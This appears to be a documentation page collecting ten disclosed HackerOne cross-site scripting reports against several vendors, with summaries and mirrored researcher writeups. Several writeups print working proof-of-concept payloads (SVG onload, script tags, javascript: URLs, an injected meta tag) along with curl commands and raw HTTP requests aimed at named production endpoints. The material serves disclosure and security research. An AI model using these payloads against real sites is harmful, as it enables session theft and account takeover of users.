---
title: "Cross-Site Scripting (XSS)"
description: "10 disclosed Cross-Site Scripting (XSS) reports."
sidebar:
  order: 6
  badge:
    text: "10"
---

**10** disclosed reports classified as **Cross-Site Scripting (XSS)**.

Severity breakdown: <span class="sev sev-critical">critical</span> 5 · <span class="sev sev-high">high</span> 5

### [XSS on using the legacy "Graphie To Png" API](https://hackerone.com/reports/2846011)

<span class="sev sev-critical">critical</span> **Khan Academy** by sikn · HackerOne · disclosed 2025-02-06

The legacy "Graphie To Png" API was vulnerable to exploitation. An attacker could upload malicious graphies that included harmful SVG and JSON data. The SVG contained an `onload` attribute that executed arbitrary JavaScript. The JSON data modified the content of labels, causing the graphie renderer to inject the attacker's code into the DOM.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
An attacker can can upload malicious graphies via (http://graphie-to-png.kasandbox.org/) and (http://graphie-to-png.khanacademy.systems/) that exploit the graphie renderer.
The attack targets any page that has a graphie (`khanacademy.org`!!), as well as `cdn.kastatic.org` and `ka-perseus-graphie.s3.amazonaws.com`

# Proof of concept
## Step 1: Uploading a malicious graphie
consider the following example where https://ka-perseus-graphie.s3.amazonaws.com/2122427aa8dc4ef2a59058bc1a7a934ba6ca6747.svg is used in an article, we will override it by uploading the same JS but with malicious SVG and JSON data (because the hash is a hash of the JS).

1. **Malicious SVG:** The SVG is modified to include a malicious `onload` attribute.
ʼʼʼhtml
<svg ... onload="alert('SIKN')">...</svg>
ʼʼʼ
2. **Malicious JSON:** A label is modified with `typesetAsMath: false`, causing the graphie renderer to inject our code to DOM. This is what will target `khanacademy.org`
ʼʼʼjson
{
	"labels": [
		{
			"content": "<script>alert('SIKN')</script>",
			"typesetAsMath": false,
			...
		},
		...
	],
	...
}
ʼʼʼ
ʼʼʼjs
var form = new FormData();
form.append("js", ORIGINAL_JS);
form.append("svg", XSS_SVG);
form.append("other_data", JSON.stringify(XSS_JSON));

await fetch("http://graphie-to-png.kasandbox.org/svg", {
    "method": "POST",
    "body": form
}).then(r=>r.text())
ʼʼʼ


## Step 2: Wait patiently
Wait until cdn.kastatic.org updates its cache, for this example I had already prepared it by not caching the original graphie (https://cdn.kastatic.org/ka-perseus-graphie/2122427aa8dc4ef2a59058bc1a7a934ba6ca6747.svg)

As for the malicious JSON, using the devtools override feature to simulate an attack shows that it works:
{F3766148}

## Impact

XSS on pages that use graphies, potentially leading to account takeovers.
```

</details>

---

### [Reflected XSS in https://nin.mtn.ng/nin/success?message=lol&amp;nin=&lt;VULNERABLE&gt;](https://hackerone.com/reports/2039384)

<span class="sev sev-critical">critical</span> **MTN Group** by hazemhussien99 · HackerOne · disclosed 2024-10-05

The reflected XSS vulnerability was found in the 'nin' parameter of the 'https://nin.mtn.ng/nin/success' endpoint. Successful exploitation allowed an attacker to execute arbitrary JavaScript in the victim's browser.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
###Summary:
Hello team,
Found a reflected XSS on one your domains i believe https://nin.mtn.ng/nin/success?message=msg&nin= as the nin parameter is vulnerable.
Please check the following PoC:
Run the following command from a terminal:
curl -ski "https://nin.mtn.ng/nin/success?message=lol&nin=<script>alert(1)</script>"  | grep "alert"
{F2446627}

I reported this before in report #1737682 but it was closed as resolved while still vulnerable.

## Impact

Attacker could execute js in the victim's browser.
```

</details>

---

### [XSS via /api/v1/chat.postMessage](https://hackerone.com/reports/219957)

<span class="sev sev-critical">critical</span> **Rocket.Chat** by gronke · HackerOne · disclosed 2024-08-10

The victim could craft a custom message using the REST API that, once seen by the observer, executed arbitrary code in the context of the client user. The vulnerability was present in the attachment fields, where the first field's value could be used to inject HTML tags.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
> NOTE! Thanks for submitting a report! Please replace *all* the [square] sections below with the pertinent details. Remember, the more detail you provide, the easier it is for us to verify and then potentially issue a bounty, so be sure to take your time filling out the report!

**Summary:** An attacker can craft a custom message using the REST API that, once seen by the observer, executes arbitrary code in the context of the client user.

**Description:** According to the API documentation chat messages can have attachments. These attachments then can have fields which contain a title and subtitle for the attachment. When the attachment has an `image_url` assigned, the first field's value can be used to inject HTML tags. For example <img onload=""> can be used to execute arbitrary code. `<` must be the leading character of the field's value property.

## Releases Affected:

  * Client App (OSX)
  * Firefox 48 (Debian)
  * Firefox 52 (OSX)
  * Chrome 58 (OSX)

## Steps To Reproduce (from initial installation to vulnerability):

  1. Create a Channel or get obtain a RoomId of a private conversation
  2. Login to the Rest API
  3. Send crafted message

## Supporting Material/References:

ʼʼʼbash
# Login to get Auth Token and User Id
curl http://127.0.0.1:3000/api/v1/login -d "username=<USER_NAME>&password=[REDACTED]"

# Send crafted message
curl -H "X-Auth-Token: <USER_TOKEN>" -H "X-User-Id: <USER_ID>" http://127.0.0.1:3000/api/v1/chat.postMessage -d "channel=<CHANNEL_NAME>&attachments[0][image_url]=/assets/logo&attachments[0][fields][0][title]=&attachments[0][fields][0][value]=<img src=/assets/logo width=1 height=1 onload=alert('XSS4') />You're Pwned!"
ʼʼʼ

## Suggested mitigation

  * Encode all user inputs to HTML entities
```

</details>

---

### [Stored XSS on LinkedIn App via iframe tag in Article](https://hackerone.com/reports/2212950)

<span class="sev sev-critical">critical</span> **LinkedIn** by domg · HackerOne · disclosed 2024-02-28

A stored XSS vulnerability was reported in the LinkedIn Article feature, where a malicious JavaScript payload could be embedded in the URL field of an iframe. When such an article was published and accessed on the LinkedIn Mobile App, the malicious JavaScript was executed in the victim's context. The issue was resolved, and a bounty was paid to the researcher.

---

### [New XSS vector in ReaderMode with %READER-TITLE-NONCE%](https://hackerone.com/reports/1436142)

<span class="sev sev-critical">critical</span> **Brave Software** by nishimunea · $1,000 · HackerOne · disclosed 2023-06-22

A new XSS vulnerability was discovered in Brave iOS 1.31.1 and higher, which allowed attackers to execute malicious scripts on ReaderMode pages. The vulnerability was caused by a relaxation of the CSP rule, which allowed scripts with `nonce-%READER-TITLE-NONCE%` to be executed. Attackers could exploit the `%READER-CREDITS%` vector to embed a malicious script in the `&lt;meta name="author"&gt;` tag, which would execute when the page was displayed in ReaderMode. This vulnerability could allow attackers to steal cross-origin pages that had been converted to ReaderMode and gain access to Brave's privileged pages.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:
Previously, script execution in ReaderMode pages was prohibited by CSP. However, three months ago, [this commit](https://github.com/brave/brave-ios/pull/4209/files#diff-eaeef15a290e9e5e9bcaae784f18d874f8c932dfa3de416a5820eccd6b2d8cfbR54) partially relaxed the CSP and scripts with `nonce-%READER-TITLE-NONCE%` are now allowed to be executed. This relaxation of the CSP rule can be exploited for XSS attacks on ReaderMode pages.

Here, the attack vector is `%READER-CREDITS%` which is also [included in the ReaderMode HTML template](https://github.com/brave/brave-ios/blob/6f667506228eeff77daf4df7c9dddae22eb0ad1b/Client/Frontend/Reader/Reader.html#L18). The `%READER-CREDITS%` is replaced with the value of the `<meta name="author">` tag in the original page, but then the HTML tags are not escaped. So, when the following meta tag is embedded in the original page and the page is displayed in ReaderMode, [this Swift code](https://github.com/brave/brave-ios/blob/6f667506228eeff77daf4df7c9dddae22eb0ad1b/Client/Frontend/Reader/ReaderModeUtils.swift#L30)  replaces `%READER-TITLE-NONCE%` with the correct nonce value.
ʼʼʼ
<meta name="author" content="Evil &lt;script nonce=%READER-TITLE-NONCE%&gt;alert(document.location);&lt;/script&gt;!--">
ʼʼʼ

As a result, the malicious script will be executed on a page `http://localhost:6571/reader-mode?uri={uri}&uuidkey={value}`.
In Brave, all readalized pages are hosted on `http://localhost:6571`. Therefore, through this XSS, any cross-origin pages, that has been converted to ReaderMode, can be stolen by embedding an iframe and reading out them. Also, please find that the `uuidkey` is included in the URL query string. By obtaining this key, the attacker can gain access to Brave's privileged pages.

## Products affected: 

 * Brave iOS 1.31.1 and higher (including the latest Nightly)

## Steps To Reproduce:

 * Show https://csrf.jp/2021/brave/author_xss.php
 * Push reader mode button on the address bar
 * An alert dialog is shown

## Supporting Material/References:

 * See the screenshot of the alert dialog when the bug is reproduced.

## Impact

* Any cross-origin pages, that has been converted to ReaderMode, can be stolen
* Attacker can gain access to Brave's privileged pages
```

</details>

---

### [Stored XSS in AREA tutorials](https://hackerone.com/reports/3008066)

<span class="sev sev-high">high</span> **Autodesk** by i_0x0 · HackerOne · disclosed 2025-08-25

A stored cross-site scripting (XSS) vulnerability was discovered in the AREA tutorials feature. The vulnerability could have allowed an attacker to inject malicious JavaScript code when publishing a tutorial. The vulnerability was reported and fixed by Autodesk.

---

### [XSS on Amazon Aquisition:  elemental](https://hackerone.com/reports/3205667)

<span class="sev sev-high">high</span> **AWS VDP** by muhammad_kasim · HackerOne · disclosed 2025-07-22

The XSS vulnerability on Amazon's acquisition of Elemental was identified and addressed. The summary provided a brief overview of the issue.

---

### [Potential XSS Vulnerability in Acronis Login Callback URL](https://hackerone.com/reports/2611305)

<span class="sev sev-high">high</span> **Acronis** by kindone · HackerOne · disclosed 2024-11-06

The Acronis login callback URL was found to be vulnerable to cross-site scripting (XSS) attacks. The redirectUrl parameter in the URL was not properly sanitized, allowing an attacker to inject arbitrary JavaScript code. This could have been exploited to steal user session cookies.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary
The login callback URL, https://learn.acronis.com/portal/, is vulnerable to Cross-Site Scripting (XSS) attacks. When a user logs in and is redirected to this URL, the redirectUrl parameter is not properly sanitized, allowing an attacker to inject arbitrary JavaScript code. This code could be used to steal the user's session cookie, perform phishing attacks, or deface the website.

## Steps To Reproduce
I was able to exploit this vulnerability by crafting a URL that included malicious JavaScript code in the redirectUrl parameter. When a user clicks on this URL and logs in, the injected code is executed in the user's browser.

For example, the following URL would display an alert containing the website domain: https://learn.acronis.com/portal/login-callback?redirectUrl=javascript:alert(document.domain)

An attacker could replace the alert with malicious code that steals the user's session cookie or redirects the user to a phishing website.

{F3449354}

## Impact

This vulnerability could allow an attacker to:

-    Steal user session cookies
 -   Perform phishing attacks
  -  Deface the website
   - Take control of user accounts
```

</details>

---

### [Blind XSS on admin.acronis.com via delete account form on account.acronis.com](https://hackerone.com/reports/666040)

<span class="sev sev-high">high</span> **Acronis** by mubassirpatel · HackerOne · disclosed 2024-10-30

Blind XSS vulnerability was discovered on admin.acronis.com. The vulnerability could be triggered by sending a payload during the account deletion process on account.acronis.com.

---

### [Stored xss at https://█.8x8.com/api/█/ID](https://hackerone.com/reports/2078490)

<span class="sev sev-high">high</span> **8x8** by pentestor · $1,337 · HackerOne · disclosed 2023-10-30

A vulnerability was reported where stored data could be modified to introduce malicious JavaScript that would execute in a victim's browser when the data was retrieved. The issue was isolated to a randomly generated identifier. The development team addressed the issue by implementing additional access controls and sanitizing user input to prevent the introduction of unauthorized code.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:
hey , 
i found a stored  xss at `https://██████.8x8.com/api/██████mentInfoById/ID` , when i analysis javascript code i understand user can modify her ip address with endpoint `https://███.8x8.com/api/patchPaymentMethod/ID` , next point i understand when we open    `https://████████.8x8.com/api/██████████mentInfoById/ID` server set `Content-Type: text/html;charset=UTF-8` , this was interesting point , then i modify ip address with this request:
ʼʼʼ
POST /api/patchPaymentMethod/█████████ HTTP/2
Host: ███.8x8.com
Cookie: ajs_anonymous_id=13b1ab4c-87f5-4dbb-967b-066b6d7efd1e; _gcl_au=1.1.275521026.1689699475; _fbp=fb.1.1689701587161.1730712436; __cf_bm=MloB4oUJmeviUXpE1GRUn8TtqbE4CwVEttuZr9tUrOQ-1689845706-0-AWJDz0q9F1c0CmKcbShEYyS7Qqsfd88Gb9W9YsIXUoHhnP/aHA+wGRccAnb8GxD1HBTGXJ71aHh7XzOojjLP/sg=
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Te: trailers
Content-Type: application/json
Content-Length: 112

{
              "ipAddress": "<svg on onload=(alert)(document.domain)>",
"callBackURL":"dssdsd"
            }
ʼʼʼ
now i get response : 
ʼʼʼ
HTTP/2 400 Bad Request
Date: Thu, 20 Jul 2023 23:30:32 GMT
Content-Length: 0
Cache-Control: no-cache, no-store, max-age=0, must-revalidate
Expires: 0
Pragma: no-cache
Strict-Transport-Security: max-age=31536000 ; includeSubDomains
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-Gk-Traceid: e97be98a-d5e6-4fce-a6a5-4d5f6d28b02a
X-Regional-Id: usw2-gk-65dc71e19a79
X-Served-Epoch: 1689895832189
X-Xss-Protection: 1; mode=block
Cf-Cache-Status: DYNAMIC
Set-Cookie: __cf_bm=7dklJH6I0nIayzUSs2ga_6bhxG_AZTclwDwaUIaKeBQ-1689895832-0-AQvIhwqEdRP3rLeIkHe1u4gqwspbam+/6s7/WEIOEsrvvvpuOSaaBNi36GsWEVNOGQWbRBz4Z89eCgjOTdOWGv0=; path=/; expires=Fri, 21-Jul-23 00:00:32 GMT; domain=.8x8.com; HttpOnly; Secure; SameSite=None
Server: cloudflare
Cf-Ray: 7e9efe156adf41f9-EWR


ʼʼʼ

then i check url : https://█████████.8x8.com/api/██████████mentInfoById/████ 
and i seen ip address updated and █████load successfully executed : 
█████████
  
## Steps To Reproduce:
[add details for how we can reproduce the issue]

  1. open url : https://███.8x8.com/api/████mentInfoById/█████ 
  1. you can see my injected ████████load executed :D 

## Supporting Material/References:
███

## Impact

Stealing cookies and executed javascript in victim browser
```

</details>

---
